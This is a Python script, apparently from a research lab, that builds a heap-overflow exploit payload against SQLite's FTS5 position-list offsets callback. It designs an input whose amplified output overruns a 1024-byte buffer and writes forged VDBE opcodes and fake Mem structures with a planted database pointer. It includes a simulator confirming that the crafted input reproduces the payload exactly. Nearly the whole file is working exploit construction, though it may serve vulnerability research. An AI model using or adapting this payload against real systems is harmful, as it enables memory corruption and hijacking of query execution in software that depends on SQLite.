#!/usr/bin/env python3
"""model.py - build the Issue 4 generalized output stream S (VdbeOp frame) and
its inverse (input poslist) for the issue4-gen lab.

Model (SQLite 3.54.0 fts5PoslistOffsetsCallback, detail=column, colset C):
  iRead = 0, iWrite = 0
  for each input varint v (0 <= v <= 0x7fffffff):
      iRead = iRead + v - 2
      if iRead in C:
          emit putvarint(i64)(iRead + 2 - iWrite)
          iWrite = iRead
The emitted byte stream S is therefore a concatenation of canonical varints
whose decoded deltas d_k drive the emitted walk
      w_k = w_{k-1} + d_k - 2      (w_{-1} = 0)
with every w_k in C (the query column filter) and C subset of [0, nCol-1].
A negative delta d_k (9-byte varint ff*8 xx, d = xx-256, drop D = 258-xx) is
produced by walking iRead down through values NOT in C with 1-byte varints
(v=0: -2, v=1: -1) and a final 1-byte landing varint; this is where the
output/input size amplification comes from.

Target S for the 2-MATCH scenario (length 2024 = 1024 out block + 1000 aOp):
  [0,1024)     P : 102 home cycles [0x05, ff*8 ff] (w: 0->3->0), 3 pads 0x02,
                   jump byte to a=7                         (ends w=7)
  [1024,1144)  A : 3 forged VdbeOp slots (Integer p1=2 p2=1; ResultRow p1=1
                   p2=1; Halt p1=0), fixed bytes            (ends w=0)
  [1144,1888)  B : 74 home cycles, 3 pads, jump byte to v0=122 (ends w=122)
  [1888,2024)  T : apCsr[0..2] = 0 (24 o), aVar[0..1] (2 Mem, db=0x6000...0)
                   = 136 fixed bytes                        (ends w=42)
Output length 2024 -> exactly 1000 bytes past the 1024-byte out block.
Input length 792 <= 1016 -> nSpace stays 1024 (smallest pow2 >= nIn+8).
"""
import struct

FTS5_MAIN_PREFIX = 0x30
HOME_HI = 0x05          # +3 (w: L -> L+3)
DROP = bytes([0xFF] * 8 + [0xFF])   # varint(-1): w -> w-3
PAD = 0x02              # delta 2: w -> w

OP_INTEGER = 72
OP_RESULTROW = 85
OP_HALT = 71


def putvarint_signed(v):
    """sqlite3Fts5PutVarint(p, (u64)(i64)v)"""
    u = v & 0xFFFFFFFFFFFFFFFF
    if u <= 0x7F:
        return bytes([u])
    if u <= 0x3FFF:
        return bytes([((u >> 7) & 0x7F) | 0x80, u & 0x7F])
    if u & 0xFF00000000000000:
        out = bytearray(9)
        out[8] = u & 0xFF
        u >>= 8
        for i in range(7, -1, -1):
            out[i] = (u & 0x7F) | 0x80
            u >>= 7
        return bytes(out)
    groups = []
    while u:
        groups.append(u & 0x7F)
        u >>= 7
    groups.reverse()
    return bytes([(g | 0x80) for g in groups[:-1]] + [groups[-1]])


def slot_bytes(op, p4type=0, p5=0, p1=0, p2=0, p3=0, p4=0, nexec=0, ncycle=0):
    """Vanilla 3.54.0 VdbeOp (SQLITE_ENABLE_STMT_SCANSTATUS), 40 bytes."""
    b = bytearray(40)
    b[0] = op & 0xFF
    b[1] = p4type & 0xFF
    struct.pack_into("<H", b, 2, p5 & 0xFFFF)
    struct.pack_into("<i", b, 4, p1)
    struct.pack_into("<i", b, 8, p2)
    struct.pack_into("<i", b, 12, p3)
    struct.pack_into("<Q", b, 16, p4 & 0xFFFFFFFFFFFFFFFF)
    struct.pack_into("<Q", b, 24, nexec & 0xFFFFFFFFFFFFFFFF)
    struct.pack_into("<Q", b, 32, ncycle & 0xFFFFFFFFFFFFFFFF)
    return bytes(b)


def program_slots(p1_val=2, rr_p1=1, rr_p2=1, halt_p1=0, mode="int"):
    """mode="int": 3 slots Integer p1=P1 p2=1 ; ResultRow p1=RR_P1 p2=RR_P2 ;
    Halt.  mode="halt": slot 0 = Halt (p1=0,p2=0), slots 1..2 = 8 home cycles
    (never executed; filler with zero drift)."""
    if mode == "halt":
        return slot_bytes(OP_HALT, p1=halt_p1, p2=0) + (bytes([HOME_HI]) + DROP) * 8
    return (slot_bytes(OP_INTEGER, p1=p1_val, p2=1)
            + slot_bytes(OP_RESULTROW, p1=rr_p1, p2=rr_p2)
            + slot_bytes(OP_HALT, p1=halt_p1, p2=0))


MEM_INT = 0x0004


def tail_bytes(fake_db, segid=1, memint=MEM_INT, naive=False):
    """apCsr[0..2]=0 (24) + aVar[0] (56) + aVar[1] (56) = 136 bytes.
    Mem 3.54.0 (56 o): u 0, z 8, n 16, flags 20, enc 22, eSubtype 23, db 24,
    szMalloc 32, uTemp 36, zMalloc 40, xDel 48.
    aVar[0] = u.i=segid, flags=MEM_Int: sqlite3_bind_int64() on the second
    seek then sees pVar->flags&MEM_Int and pVar->u.i==iValue (same segid) and
    does NOT set p->expired (no reprepare -> the forged aOp is step()ed).
    aVar[1] is all zero except db.  db = fake zero buffer readable with
    pnBytesFreed==0 at +0x320 (releaseMemArray at finalisation)."""
    ptr = fake_db.to_bytes(8, "little")
    assert all(b < 0x80 for b in ptr), "pointer bytes must be < 0x80"
    m0 = bytearray(56)
    if not naive:
        struct.pack_into("<q", m0, 0, segid)
        struct.pack_into("<H", m0, 20, memint)
    m0[24:32] = ptr
    m1 = bytearray(56)
    m1[24:32] = ptr
    return bytes(24) + bytes(m0) + bytes(m1)


def _walk_end(bs, w0):
    """Walk the varints of bs starting from value w0."""
    w = w0
    vals = []
    for d, ln in parse_out(bs):
        w = w + d - 2
        vals.append(w)
    return w, vals


CYCLE = bytes([HOME_HI]) + DROP   # 10 bytes: w -> w+3 -> w


def design(fake_db=0x600000000000, p1_val=2, rr_p1=1, rr_p2=1,
           a=None, v0=124, pad_b=None, segid=1, mode="int", naive=False):
    """Return dict(S, P, A, B, T, ...).  Raises on any inconsistency.
    naive=True: aVar[0] is left as an all-zero Mem (flags=0, u=0) - the
    control case where sqlite3_bind_int64() sees a changed value and sets
    p->expired=1, so sqlite3_step() re-prepares instead of running the aOp."""
    if a is None:
        a = 9 if mode == "halt" else 7
    A = program_slots(p1_val, rr_p1, rr_p2, mode=mode)
    T = tail_bytes(fake_db, segid=segid, naive=naive)
    # P (1024 bytes): home cycles from w=0, pads (0x02: w->w), jump to a
    jump_p = a + 2
    assert 0 <= jump_p <= 127
    tail_len_p = 1
    rest = 1024 - tail_len_p
    cycles_p = rest // len(CYCLE)
    pad_p = rest - cycles_p * len(CYCLE)
    P = CYCLE * cycles_p + bytes([PAD]) * pad_p + bytes([jump_p])
    assert len(P) == 1024
    # A (120 bytes), entry a
    a_end, a_vals = _walk_end(A, a)
    assert min(a_vals) >= 0, ("A walk negative", min(a_vals))
    # B (744 bytes): steer down to 0 with 0x00 bytes (-2 each), then cycles
    # (0->3->0), pads, jump to v0
    assert a_end >= 0
    steer = bytes([0x00]) * (a_end // 2)
    assert a_end - 2 * (a_end // 2) == a_end % 2, "odd A end"
    if a_end % 2:
        # fall back to a 0x01 byte for an odd remainder
        steer = bytes([0x00]) * ((a_end - 1) // 2) + b"\x01"
    jump_b = v0 + 2
    assert 0 <= jump_b <= 127
    rest_b = 744 - len(steer) - 1
    cycles_b = rest_b // len(CYCLE)
    pad_b = rest_b - cycles_b * len(CYCLE)
    B = steer + CYCLE * cycles_b + bytes([PAD]) * pad_b + bytes([jump_b])
    assert len(B) == 744
    S = P + A + B + T
    assert len(S) == 2024
    return {"S": S, "P": P, "A": A, "B": B, "T": T, "fake_db": fake_db,
            "a": a, "v0": v0, "cycles_p": cycles_p, "pad_p": pad_p,
            "cycles_b": cycles_b, "pad_b": pad_b, "steer_b": steer}


def parse_out(S):
    """Decode S as SQLite/FTS5 varints; signed i64 value for each."""
    out = []
    i = 0
    n = len(S)
    while i < n:
        v = S[i]
        if v < 0x80:
            out.append((v, 1))
            i += 1
            continue
        j = i + 1
        val = v & 0x7F
        # 2..8 byte varint: 7 bits per byte; 9-byte: last byte is full 8 bits
        k = 1
        while j < n and k < 8:
            b = S[j]
            val = (val << 7) | (b & 0x7F)
            j += 1
            k += 1
            if not (b & 0x80):
                break
        else:
            # 8 continuation bytes consumed (k==8): 9th byte full 8 bits
            if j < n:
                val = (val << 8) | S[j]
                j += 1
                k = 9
        if k == 9 or val >= (1 << 63):
            val = val - (1 << 64)
        out.append((val, j - i))
        i = j
    return out


def walk(S):
    """Emitted walk w_k = w_{k-1} + d_k - 2 starting from w_{-1}=0."""
    w = 0
    ws = []
    ds = []
    for d, ln in parse_out(S):
        w = w + d - 2
        ws.append(w)
        ds.append((d, ln))
    return w, ws, ds


def build_input(S, C):
    """Build the input poslist (bytes) whose fts5PoslistOffsetsCallback output
    is S, for colset C.  Raises if impossible."""
    Cset = set(C)
    w = 0
    cur = 0          # iRead
    inp = bytearray()
    ws = []
    for d, ln in parse_out(S):
        w_new = w + d - 2
        if w_new not in Cset:
            raise ValueError("w_new=%d (d=%d) not in colset" % (w_new, d))
        if d >= 0:
            # direct input varint v = d lands on w_new from iRead = w
            assert cur == w, (cur, w)
            inp += putvarint_signed(d)
            cur = w_new
        else:
            # descend from cur=w to an invisible x in [w_new-125, w_new+2]\C,
            # using 1-byte steps (v=0: -2, v=1: -1), then land with v=w_new+2-x
            x = cur
            steps = []
            ok = False
            while x >= w_new - 125:
                if x <= w_new + 2 and x not in Cset:
                    v = w_new + 2 - x
                    if 0 <= v <= 127:
                        steps.append(v)
                        ok = True
                        break
                if x - 2 in Cset and x - 1 in Cset:
                    break
                if x - 2 >= w_new - 125 and x - 2 not in Cset:
                    steps.append(0)
                    x -= 2
                elif x - 1 >= w_new - 125 and x - 1 not in Cset:
                    steps.append(1)
                    x -= 1
                else:
                    break
            if not ok:
                raise ValueError("no descent path from %d to %d" % (cur, w_new))
            for v in steps:
                inp.append(v)
            cur = w_new
        w = w_new
        ws.append(w)
    return bytes(inp), ws


def simulate(poslist, C):
    """Exact Python copy of fts5PoslistOffsetsCallback (3.54.0) with
    sqlite3Fts5GetVarint32 semantics (1-3 byte direct; >=4 byte masked)."""
    Cset = set(C)
    i = 0
    iRead = 0
    iWrite = 0
    out = bytearray()
    n = len(poslist)
    while i < n:
        a = poslist[i]
        if not (a & 0x80):
            v = a
            i += 1
        else:
            b = poslist[i + 1]
            if not (b & 0x80):
                v = ((a & 0x7F) << 7) | b
                i += 2
            else:
                c = poslist[i + 2]
                if not (c & 0x80):
                    v = ((a & 0x7F) << 14) | ((b & 0x7F) << 7) | c
                    i += 3
                else:
                    # sqlite3Fts5GetVarint (64-bit), then & 0x7fffffff
                    j = i + 1
                    val = a & 0x7F
                    k = 1
                    while j < n and k < 8:
                        bb = poslist[j]
                        val = (val << 7) | (bb & 0x7F)
                        j += 1
                        k += 1
                        if not (bb & 0x80):
                            break
                    else:
                        if j < n:
                            val = (val << 8) | poslist[j]
                            j += 1
                            k = 9
                    v = (val & 0xFFFFFFFF) & 0x7FFFFFFF
                    i = j
        iVal = v + iRead - 2
        iRead = iVal
        if iVal in Cset:
            out += putvarint_signed(iVal + 2 - iWrite)
            iWrite = iVal
    return bytes(out), iRead, iWrite


def colset_name(i):
    return "c%d" % i


def report(design_out, verbose=True):
    S = design_out["S"]
    w_end, ws, ds = walk(S)
    C = sorted(set(ws))
    inp, ws2 = build_input(S, C)
    out, ir, iw = simulate(inp, set(C))
    n9 = sum(1 for d, ln in ds if ln == 9)
    if verbose:
        print("S len=%d  varints=%d (9-byte=%d)  walk: min=%d max=%d end=%d"
              % (len(S), len(ds), n9, min(ws), max(ws), w_end))
        print("C size=%d  max=%d  1 in C: %s" % (len(C), max(C), 1 in C))
        print("input len=%d  simulate==S: %s" % (len(inp), out == S))
    return {"C": C, "input": inp, "ok": out == S}


if __name__ == "__main__":
    d = design()
    r = report(d)
    print("nCol =", max(r["C"]) + 1)
    # positions of fixed regions inside S
    S = d["S"]
    print("A hex:", S[1024:1144].hex())
    print("T hex:", S[1888:2024].hex())
